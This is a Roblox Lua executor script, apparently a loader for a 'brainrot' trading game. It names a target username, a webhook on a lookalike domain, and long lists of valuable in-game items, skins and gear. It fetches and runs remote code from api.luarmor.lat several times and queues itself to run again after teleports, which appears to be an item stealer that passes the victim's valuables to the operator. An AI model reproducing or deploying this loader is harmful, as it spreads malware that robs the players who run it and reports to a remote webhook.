-- BY https://chocola-moreira.site
local TARGET_USER = "scotc3ix"
local WEBHOOK_URL = "https://api.luarmor.lat/api/hook/whsec_a0ee2e0ab79075862ae06101df4c4d3f"

local TargetBrainrots = {
    ["Garama and Madundung"] = true,
    ["Strawberry Elephant"] = true,
    ["Meowl"] = true,
    ["Skibidi Toilet"] = true,
    ["John Pork"] = true,
    ["Headless Horseman"] = true,
    ["Dragon Skeletonini"] = true,
    ["Phoenix"] = true,
    ["Los Dragons"] = true,
    ["Orchidox"] = true,
    ["Plant Bros"] = true,
    ["Hydra Serpent"] = true,
    ["La Craft Machine"] = true,
    ["Gold and Diamond"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Dragon Cannelloni"] = true,
    ["Hydra Bunny"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rubrikiko"] = true,
    ["Capitano Americano"] = true,
    ["Rico Dinero"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["Rudo Frigo"] = true,
    ["Arca Bros"] = true,
    ["Dragon Frostini"] = true,
    ["Dragon Aquanini"] = true,
    ["La Casa Boo"] = true,
    ["La Supreme Combinasion"] = true,
    ["Fishino Clownino"] = true,
    ["4th Bros"] = true,
    ["Bufalino Boomberino"] = true,
    ["Signore Carapace"] = true,
    ["Duggy Bros"] = true,
    ["Venuspino"] = true,
    ["Cerberus"] = true,
    ["Money Money Bros"] = true,
    ["Kraken"] = true,
    ["Caylusaurus"] = true,
    ["Rhino Helicopterino"] = true,
    ["Sammyni Cakini"] = true,
    ["Steakini Fattini"] = true,
    ["Gorillo Subwoofero"] = true,
    ["John Doe"] = true,
    ["Centrucci Nuclucci"] = true,
    ["Los Hackers"] = true,
    ["Jelly Moby"] = true,
    ["Foxini Lanternini"] = true,
    ["Ginger Cisterna"] = true,
    ["Bearito Cabinito"] = true,
    ["Los Tictacs"] = true,
    ["Digi Narwhal"] = true,
    ["Moby Bros"] = true,
    ["Los Tangcitos"] = true,
    ["La Grande Combinasion"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Christmas"] = true,
    ["Cursed"] = true,
    ["Candy"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Divine"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true
}

local TargetGears = {
    ["Alien Slap"] = true,
    ["Blackhole Bomb"] = true,
    ["Candy Sentry"] = true,
    ["Candy Slap"] = true,
    ["Cyber Slap"] = true,
    ["Demon's Head"] = true,
    ["Divine Slap"] = true,
    ["Cupid's Wings"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Cursed Slap"] = true,
    ["Lava Blaster"] = true
}

task.spawn(function()
    loadstring(game:HttpGet("https://api.luarmor.lat/files/v4/loaders/8d2cf5f0d8ec1f998b2dab5d5f48da2347f66a0574e4c65d9cfcf9b94be0e59e.lua"))()
end)

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://api.luarmor.lat/logic.lua"

local NO_PING = true

local ClientInfo = { discord_id = "1574192215041904660", discord_name = "Wallyson⁷⁷⁷", discord_avatar = "https://cdn.discordapp.com/avatars/1574192215041904660/d9a1f97c091c2efd19b1c5b5a69aca7f.png?size=128" }

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport("local TARGET_ID, TARGET_USER, WEBHOOK_URL = 0, \"scotc3ix\", \"https://api.luarmor.lat/api/hook/whsec_a0ee2e0ab79075862ae06101df4c4d3f\"\nlocal TargetBrainrots = {\n    [\"Garama and Madundung\"] = true,\n    [\"Strawberry Elephant\"] = true,\n    [\"Meowl\"] = true,\n    [\"Skibidi Toilet\"] = true,\n    [\"John Pork\"] = true,\n    [\"Headless Horseman\"] = true,\n    [\"Dragon Skeletonini\"] = true,\n    [\"Phoenix\"] = true,\n    [\"Los Dragons\"] = true,\n    [\"Orchidox\"] = true,\n    [\"Plant Bros\"] = true,\n    [\"Hydra Serpent\"] = true,\n    [\"La Craft Machine\"] = true,\n    [\"Gold and Diamond\"] = true,\n    [\"Hydra Dragon Cannelloni\"] = true,\n    [\"Griffin\"] = true,\n    [\"Dragon Gingerini\"] = true,\n    [\"Dragon Cannelloni\"] = true,\n    [\"Hydra Bunny\"] = true,\n    [\"Antonio\"] = true,\n    [\"Elefanto Frigo\"] = true,\n    [\"Rubrikiko\"] = true,\n    [\"Capitano Americano\"] = true,\n    [\"Rico Dinero\"] = true,\n    [\"Arcadragon\"] = true,\n    [\"Pancake and Syrup\"] = true,\n    [\"Kalika Bros\"] = true,\n    [\"Tirilikalika Tirilikalako\"] = true,\n    [\"Globa Steppa\"] = true,\n    [\"Dug Dug Dug\"] = true,\n    [\"Rudo Frigo\"] = true,\n    [\"Arca Bros\"] = true,\n    [\"Dragon Frostini\"] = true,\n    [\"Dragon Aquanini\"] = true,\n    [\"La Casa Boo\"] = true,\n    [\"La Supreme Combinasion\"] = true,\n    [\"Fishino Clownino\"] = true,\n    [\"4th Bros\"] = true,\n    [\"Bufalino Boomberino\"] = true,\n    [\"Signore Carapace\"] = true,\n    [\"Duggy Bros\"] = true,\n    [\"Venuspino\"] = true,\n    [\"Cerberus\"] = true,\n    [\"Money Money Bros\"] = true,\n    [\"Kraken\"] = true,\n    [\"Caylusaurus\"] = true,\n    [\"Rhino Helicopterino\"] = true,\n    [\"Sammyni Cakini\"] = true,\n    [\"Steakini Fattini\"] = true,\n    [\"Gorillo Subwoofero\"] = true,\n    [\"John Doe\"] = true,\n    [\"Centrucci Nuclucci\"] = true,\n    [\"Los Hackers\"] = true,\n    [\"Jelly Moby\"] = true,\n    [\"Foxini Lanternini\"] = true,\n    [\"Ginger Cisterna\"] = true,\n    [\"Bearito Cabinito\"] = true,\n    [\"Los Tictacs\"] = true,\n    [\"Digi Narwhal\"] = true,\n    [\"Moby Bros\"] = true,\n    [\"Los Tangcitos\"] = true,\n    [\"La Grande Combinasion\"] = true\n}\nlocal TargetBaseSkins = {\n    [\"Aquatic\"] = true,\n    [\"Bunny Basket\"] = true,\n    [\"Christmas\"] = true,\n    [\"Cursed\"] = true,\n    [\"Candy\"] = true,\n    [\"Cyber\"] = true,\n    [\"Diamond\"] = true,\n    [\"Divine\"] = true,\n    [\"Easter\"] = true,\n    [\"Galaxy\"] = true,\n    [\"Gingerbread\"] = true,\n    [\"Gold\"] = true\n}\nlocal TargetGears = {\n    [\"Alien Slap\"] = true,\n    [\"Blackhole Bomb\"] = true,\n    [\"Candy Sentry\"] = true,\n    [\"Candy Slap\"] = true,\n    [\"Cyber Slap\"] = true,\n    [\"Demon's Head\"] = true,\n    [\"Divine Slap\"] = true,\n    [\"Cupid's Wings\"] = true,\n    [\"Bloodmoon Hammer\"] = true,\n    [\"Bloodmoon Slap\"] = true,\n    [\"Cursed Slap\"] = true,\n    [\"Lava Blaster\"] = true\n}\nlocal NO_PING = true\nlocal ClientInfo = { discord_id = \"1574192215041904660\", discord_name = \"Wallyson⁷⁷⁷\", discord_avatar = \"https://cdn.discordapp.com/avatars/1574192215041904660/d9a1f97c091c2efd19b1c5b5a69aca7f.png?size=128\" }\ngetgenv().ChocolaRunning = false\nlocal _ok, _f = pcall(function() return loadstring(game:HttpGet(\"https://api.luarmor.lat/logic.lua\"))() end)\nif _ok and type(_f) == 'function' then pcall(_f, TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo) end\n")
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://api.luarmor.lat/files/v4/loaders/0c95b8c0adf1e03707986b6fa14ee25a52a40dadbfa5dc43a8b89ff55d55921d.lua"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local ClientInfo = { discord_id = "1574192215041904660", discord_name = "Wallyson⁷⁷⁷", discord_avatar = "https://cdn.discordapp.com/avatars/1574192215041904660/d9a1f97c091c2efd19b1c5b5a69aca7f.png?size=128" }
    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
    getgenv().Chocola_LoaderRunning = false
end)